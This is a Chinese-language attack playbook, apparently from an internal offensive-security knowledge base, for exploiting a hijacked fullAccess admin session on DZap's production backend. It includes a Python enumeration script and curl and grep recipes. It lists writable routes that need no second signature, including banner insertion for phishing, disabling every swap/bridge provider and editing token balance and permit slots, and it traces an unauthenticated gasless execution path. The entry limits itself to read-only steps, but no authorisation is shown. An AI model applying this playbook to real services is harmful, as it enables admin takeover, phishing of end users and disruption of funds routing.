# DZap 后台 fullAccess 会话的「可利用深度」判定：管理面批量读生产数据 + 源码级分层出「无第二签名」的写面

**一句话**：拿到后台 fullAccess Bearer 之后，先用 12 条管理接口做一次批量只读枚举（**10 条 200 取到生产数据 + 3 条 400 参数缺失**是"真越过鉴权"的关键判据），
再用源码把 8 个 router 的中间件链逐条对一遍，把写面分成两档：
**有第二道 EOA 签名（打不动）** 与 **仅需会话即可写生产（可动）**。
资金动作在**第三层**——KMS 私钥 + 数据驱动，不在这两层里。

- 关系：本条**不覆盖"怎么拿到会话"**（那是 kb#28980：MongoDB `app.adminportalusers` 写 `role=fullAccess` + SIWE 换 Bearer）。
  本条只回答**"拿到会话之后能打多深、哪里是硬墙"**，两者接续使用，不重复。

---

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 会话 | 一枚 `role=fullAccess`、`routes=[{"method":"*","path":"/{*path}"}]` 的 Bearer（取法见 kb#28980），有效期 12h |
| 出网 | 能直连 API 主机；`curl --noproxy '*'` / `urllib ProxyHandler({})`（走 mitm 会被边缘改写 → 假阴性） |
| 源码（强烈建议） | 任一 `core-backend` 构建产物或仓库（`dist/src/app/*/router.*` 或 TS 源）。**没有源码也能做完第 3 节，做不了第 5 节** |
| 口径 | 只读枚举 + 源码判读。写面**只做可达性判定，不实际调用**（见第 8 节红线） |

---

## 2. 会话有效性自检（第一发）

```bash
TOK='<REDACTED>'                 # 12h Bearer
H='https://api.<domain>'
curl -sS --noproxy '*' "$H/v1/admin-auth/me" \
  -H "Authorization: Bearer $TOK" \
  -H "Origin: https://<admin-portal-domain>"
```

判据（三条同时成立才是**真会话**，不是网关回显）：

- `200`，响应体含 `address` = 你自己的那个 EOA；
- `role` 为高权角色（本例 `fullAccess`）；
- `routes` 为通配：`[{"method":"*","path":"/{*path}"}]` —— 这一条决定后面所有 `/v1/*` 管理面是否都在 ACL 内。

对照：去掉 `Authorization` 头必须变 `401 {"error":"Not signed in",...}`；若去掉仍 200，说明打到的是静态兜底或边缘缓存，结论作废。

---

## 3. 12 条管理接口批量枚举（只读，主力证据）

### 3.1 脚本

```python
# adm_enum.py  —— 换目标只改 BASE / TOK / EPS
import json, time, urllib.request, urllib.error

TOK  = json.load(open('./token.json'))['token']
BASE = 'https://api.<domain>'
H = {'Authorization': 'Bearer ' + TOK,
     'Origin': 'https://<admin-portal-domain>',
     'Accept': 'application/json',
     'User-Agent': 'curl/8.5'}

def get(path):
    req = urllib.request.Request(BASE + path, headers=H, method='GET')
    try:
        r = urllib.request.urlopen(req, timeout=25)      # 更保险：opener 用 ProxyHandler({})
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

EPS = [
  '/v1/admin-auth/me',
  '/v1/integrator/list',
  '/v1/integrator/requests?limit=100',
  '/v1/api-key/integrator/<integratorId>',
  '/v1/api-key/integrator/<integratorId>/count',
  '/v1/api-key/admin/stats?label=<label>&from=2026-01-01&to=2026-11-13',
  '/v1/campaign',
  '/v1/config/providers/manage/list',
  '/v1/banner',
  '/v1/user/admin/utm-stats',
  '/v1/user/admin/retention',
  '/v1/tools/detect-chains',
]

out = {}
for p in EPS:
    st, b = get(p)
    out[p] = {'status': st, 'len': len(b), 'body': b[:400].decode('utf-8', 'replace')}
    print(p, st, len(b))
    print('   ', b[:220].decode('utf-8', 'replace').replace('\n', ' '))
    time.sleep(0.4)          # 串行 ≥0.4s，遇 429 退避 60s
json.dump(out, open('enum_admin.json', 'w'), indent=1)
```

### 3.2 实测结果（本实例，12 条里 10 条 200 / 2–3 条 400 参数缺失）

| 接口 | 状态 / 体积 | 读到了什么（资金面相关性） |
|---|---|---|
| `GET /v1/admin-auth/me` | 200 / 120B | `address` + `role=fullAccess` + 通配 `routes` |
| `GET /v1/integrator/list` | 200 / 5944B | **全量 integrator（18 个）**：`services.swapBridge.address`（手续费归集收款地址）+ `feeMode` / `fee.bps` / `protocolSharePercent` —— 资金归集面物料 |
| `GET /v1/api-key/integrator/<id>` | 200 / 11948B | **在役 API key（18 把）**：`apiKeyHash` + `label` + `rateLimit` / `rateLimitForRoutes` |
| `GET /v1/api-key/integrator/<id>/count` | 200 / 43B | `{"activeKeyCount":18}` |
| `GET /v1/campaign` | 200 / 6475B | 全量生产活动（`_id` / `id` / `name` / `startDate` / `endDate` / `reward`） |
| `GET /v1/config/providers/manage/list` | 200 / 48526B | **全量 provider 开关**（`providerId` / `service` / `enabled` / `environment` / `updatedBy`）—— 真实运营地址 |
| `GET /v1/banner` | 200 / 8902B | 前台横幅全量（可写面的对端） |
| `GET /v1/tools/detect-chains` | 200 / 69111B | 全链 provider 矩阵 |
| `GET /v1/integrator/requests?limit=100` | 200 / 2B | `[]`（空数组也是**通过鉴权**的证据：业务层答了） |
| `GET /v1/api-key/admin/stats?label=…` | **400** / 435B | `{"error":"apiKeyLabel is required", ...}` —— 越过鉴权进到 zod 校验层 |
| `GET /v1/user/admin/utm-stats` | **400** / 59B | `startDate/endDate` 必填 |
| `GET /v1/user/admin/retention` | **400** / 62B | `granularity must be 'week' or 'month'` |

> **400 比 200 更值钱**：401/403 是鉴权层拒；**400 参数缺失 = 已过 `requireAdminSession` + ACL，进到了 handler 的 schema 校验**。
> 打任何后台时都先把"少参数 → 400 文案点名缺哪个字段"这类回执收集起来，用来证明会话真的穿过了鉴权层。

---

## 4. 本节判据（缺一条就别急着往下写报告）

1. `admin-auth/me` 返回**你自己**的地址 + 高权角色 + **通配 routes**。
2. ≥1 条业务管理接口返回**真实生产数据**（有业务语义的字段，如收款地址/费率/在役 key 的 hash/`updatedBy` 真实运营地址）。
3. ≥1 条接口回 **400 参数校验错误**（证明进入业务层，不是网关统一拦截）。
4. 移除 Bearer 后同接口变 **401**（负控）。

---

## 5. 源码级：把写面按「有没有第二道签名」分层（最有复用价值的一段）

### 5.1 定位方法（换语言/框架照抄思路）

```bash
R=<源码或 dist 目录>
# ① 谁在用会话中间件
grep -rl "requireAdminSession" $R --include=router.ts
# ② 每个 router 的路由链，看清楚中间件顺序
for f in $(grep -rl requireAdminSession $R --include=router.ts); do
  echo "=== $f"; grep -nE "router\.(get|post|put|patch|delete)" "$f"
done
# ③ 哪些路由在会话之后还挂了签名校验
grep -rnE "validate[A-Za-z]*Signature" $R --include=router.ts
# ④ 签名校验到底验谁（白名单地址从哪来）
grep -rn "_ADMIN_ADDRESSES" $R/common/config/keys.ts
# ⑤ 漏挂中间件的单行（只有 controller、没有中间件）
grep -rnE "router\.(get|post|put|patch|delete)\('[^']+',\s*controller\." $R --include=router.ts
```

本实例 8 个 router 用 `requireAdminSession`：`banner / tools / api-key / integrator / user / token / campaigns / config`。
`fullAccess` 的通配 routes ⇒ **全部命中 ACL**。真正决定"能不能写"的是第二道签名。

### 5.2 有第二道 EOA 签名 → 会话在手也打不动（硬墙）

| 路由 | 第二道校验 | 验签白名单来源 | 意义 |
|---|---|---|---|
| `POST /v1/api-key/manage` | `validateApiKeyAdminSignature` | `API_KEY_ADMIN_ADDRESSES` | 发/停/改限流 API key |
| `POST /v1/integrator/manage` | `validateIntegratorSignature` | `INTEGRATOR_ADMIN_ADDRESSES` | **改 integrator 收款地址与费率 = 改资金流向**，卡点就在这 |
| `POST /v1/user/award-points` | `validateAwardPointsSignature` | `AWARD_POINTS_ADMIN_ADDRESSES` | 发积分 |

签名消息是**手工拼的字符串**（不是 EIP-712），形如：

```
Manage DZap integrator
integratorId:<id>
isActive:<true|false>
service:<JSON.stringify(service)>
[ maxActiveApiKeys:<n> ]          ← 仅在请求里带了才入消息
timestamp:<ms>
```

窗口 ±5 分钟，**无 nonce 存储**（= 同一条签名 5 分钟内可重放，但没私钥依然没用）。
判定口径：**白名单地址对应的私钥不在你手上 ⇒ 这条路直接判死**，别在上面耗时间写伪造逻辑。
例外：若目标环境没配 `*_ADMIN_ADDRESSES`，中间件会回 `500 ... signer addresses not configured` —— 只有这种环境才可能退回"仅会话可写"，是唯一值得追的分支。

### 5.3 无第二签名 → 仅凭后台会话即可写生产（本类目标的核心风险面）

| 路由 | 作用 | 危害 |
|---|---|---|
| `POST /v1/config/providers/manage` | 开关任意 swap/bridge provider（`service` ∈ {swap,bridge} × `providerId` × `enabled` × `environment`） | 关掉全部路由提供商 → 前台 swap/bridge 全瘫；或把流量逼到指定 provider |
| `POST /v1/config/providers/logo` | Cloudinary 上传，`providerId` 进路径 | 前台 provider 图标被替换（钓鱼/仿冒） |
| `POST /v1/config/providers/refresh` | 刷新 provider 缓存 | 使上面两条立即生效 |
| `POST /v1/config/chains/logo` | 同上（链图标） | 同上 |
| `POST/PUT/DELETE /v1/banner` | 前台横幅增删改 | **插钓鱼导流内容**，直接打用户 |
| `POST /v1/campaign/create`、`PATCH /:id`、`DELETE /:id` | 活动与奖励 | 伪造活动 / 改奖励口径 |
| `POST /v1/token/manage` | `action` ∈ {`add`,`update`,`remove`,`reorder`}，可写任意 `chainId` 的 token 条目：`balanceSlot` / `allowanceSlot` / `permit` 能力字段 / `verified` / `isDisabledOnSwapBridge` / `isDisabledOnZap` / `categories` | **后台唯一能改"资金路由参数"的写面**：slot 与 permit 能力字段直接决定合约怎么读余额/授权 |
| `POST /v1/api-key/refresh` | 刷新 API key 缓存 | 让 key 变更立即生效（放大器） |
| `POST /v1/integrator/refresh` | 刷新 integrator 缓存 | 同上 |
| `POST /v1/integrator/requests/:id/resolve` | 处理 integrator 申请单 | 业务状态写 |

`POST /v1/token/manage` 的请求体结构（源码 `validateTokenManagementRequest`，判断"能改什么"的关键）：

```jsonc
{
  "action": "add|update|remove|reorder",
  "chainId": 8453,                       // 必须在 supportedChainIds 内
  "data": {
    "contract": "0x…",                   // 会过 formatToken(address, chainId) 归一化
    "name": "...", "symbol": "...", "decimals": 18,
    "balanceSlot": 0 | {"layout":"solidity|vyper|erc7201","base":"<decimal string>"},
    "allowanceSlot": <同上>,
    "verified": true, "gasless": true,
    "isDisabledOnSwapBridge": {"source":false,"destination":false},
    "isDisabledOnZap": {"source":false,"destination":false},
    "categories": [{ "category":"stable","peggedTo":"...","issuer":"..." }],
    "index": 0
  }
}
```

**附带发现（零鉴权，连会话都不用）**：`POST /v1/token/refetch` 在源码里**没挂任何中间件**（`router.post('/refetch', controller.updateTokenLists)`）——
token 列表重拉是匿名可触发的写/重活操作，可用来放大缓存击穿或污染 token 元数据来源。打同类目标时优先 grep 这种"漏挂中间件"的单行。

### 5.4 分层结论（写报告直接照这个结构）

```
requireAdminSession（会话 + routes ACL）
   ├── + validate*Signature（白名单 EOA 私钥）…… 打不动：api-key/manage、integrator/manage、user/award-points
   └── 无第二签名 ……………………………………… 可写：providers/*、banner、campaign、token/manage、*/refresh
资金动作（第三层，不在这两层里）
   └── KMS 私钥 + 数据驱动 …… 见第 6 节
```

---

## 6. 资金链为什么到这里仍然打不到（判定依据，别误报"可直接动热钱包"）

源码级三条硬事实：

1. **真签名私钥全在 GCP KMS，不在 env / 库里**
   `src/common/constants/kms.ts` 的 `kmsResources` 列出全部生产签名身份，资源形如
   `projects/<proj>/locations/<region>/keyRings/<ring>/cryptoKeys/<key>`，配套地址为
   `verifier / relayer-evm / fee-verifier / gasless-executor / cctp-relayer-svm`。
   ⇒ 签名是远程 KMS 调用，**拿到数据库或 env 都签不出这些身份的交易**，除非另有 KMS IAM 权限。

2. **env 里那把 `DZAP_EXECUTOR_PRIVATE_KEY` 只是"身份"，不是资金账户**
   `grep -rn "dZapExecutorPrivateKey" src/` 只命中 `common/config/keys.ts` 一处导出，**零业务调用点**；
   实际执行走 `gaslessExecutorKMS`。它的真实用途是**签 SIWE 登录**。
   ⇒ 拿到它 ≠ 拿到热钱包。

3. **资金下发入口是"数据驱动"的，入口本身反而零鉴权**
   `POST /v1/gasless/executeTx`（`validateGaslessRequest` 只校验 chainId/permit，**无任何鉴权**）→
   `GaslessTransactionExecutor.execute({chainId, txId, permit})` →
   `getGaslessTxParamsById(txId)` 从库（`GaslessParams` 集合，跨库 `findOneAcrossDbs`）取
   `{ encodedData, value, sources }` → 解码注入 permit → 用 **KMS gasless-executor 钱包** `sendTransaction` 代发。
   ⇒ 真正的"资金下发链路"承重点在**能写 `GaslessParams.encodedData` 的那个库权限**上，
     `executeTx` 只是执行器。要动资金，评估顺序应是：**库写权限 → 能否投递 txId/encodedData → KMS IAM**，
     而不是在后台 HTTP 面上找写接口。

**这条结论的复用价值**：遇到"聚合器/中继器"类目标，看到 `executeTx` 零鉴权**不要直接判 critical**，
先确认它取数的那个集合你**能不能写**；能写才是"任意代发"，不能写就只是"用别人的 txId 触发别人已准备好的交易"。

---

## 7. 失败时的常见原因

| 现象 | 根因 | 处理 |
|---|---|---|
| `401 Not signed in` | Bearer 过期（12h）/ 被吊销 / 会话存 Redis 且已被清 | 回 kb#28980 重新 SIWE 换 token；会话是**实时读库**的，管理员行还在就能重登 |
| 全部接口 `403 {"error":"Insufficient permissions"}` | 角色不是 fullAccess，或 `adminportalroles.routes` 没给通配 | 查该 role 的 routes；本条依赖 `{"method":"*","path":"/{*path}"}` |
| 接口全 404 / 5xx | 打错 vhost（前端站 vs API 主机），或走了改写响应的代理 | 用 API 主机；`--noproxy '*'`；先跑 `admin-auth/me` 做基线 |
| 200 但 body 是 HTML | 边缘 SPA 兜底 200 | 看 `Content-Type` 与首字节；HTML 不算证据 |
| 签名写面返回 `400 signature is required` | 只挂了第二道签名门 | 这是**预期**结果——说明它确实有第二道签名，判死，转去 5.3 的写面 |
| 签名写面返回 `401 Invalid admin signature` | 白名单地址无私钥 | 同上，判死 |
| `500 ... signer addresses not configured` | 目标环境没配 `*_ADMIN_ADDRESSES` | 唯一值得追的例外：此时可能退回"仅会话可写" |
| 枚举被限流 | 管理面通常无严格限流，但边缘有 | 串行 ≥0.4s，429 退避 60s；别并发 |

---

## 8. 红线与口径

- **只读证明接管**：本节全部为 GET。写面（5.3）**只做源码级可达性判定，不实际调用**——改 provider/横幅/代币元数据都会真实影响生产用户与资金路由。
- 不打印、不落盘、不进报告：Bearer 原文、`apiKeyHash` 原文、任何私钥。证据里用 `<REDACTED>`。
- 不碰资金：不写 `GaslessParams`、不调 `executeTx`、不广播任何交易。
- 不做口令强度验证 / 字典爆破（本条全程零口令）。
- 报告里对"能写"要给**源码行号 + 中间件链**，不要只写"接口未鉴权"。

---

## 9. 溯源

- finding_id=3469 / task#233，`finding_checks.verdict=verified`、`findings.status=confirmed`；
  前序接管链 finding_id=3461（= kb#28980）。
- 执行时间/工件：2026-11-13T00:17–00:21Z，本机 `urllib`/`curl` 直连；脚本 `admin/adm_enum.py`，结果 `admin/enum_admin.json`。
- 源码：`core-backend` 仓库本机副本
  `src/app/{config,banner,campaigns,token,api-key,integrator,user,tools}/router.ts`、
  `src/app/admin-auth/middleware.ts`、`src/app/api-key/middleware/signature.ts`、
  `src/app/integrator/middleware/validateIntegratorSignature.ts`、
  `src/common/config/keys.ts`、`src/common/constants/kms.ts`、`src/app/gasless/{router,controller,services/executor}.ts`。
- 同族可组合：kb#28980（拿到会话）、kb#28970（4 条 Atlas DSN 只读面）、kb#28979（executor 私钥派生 EOA）。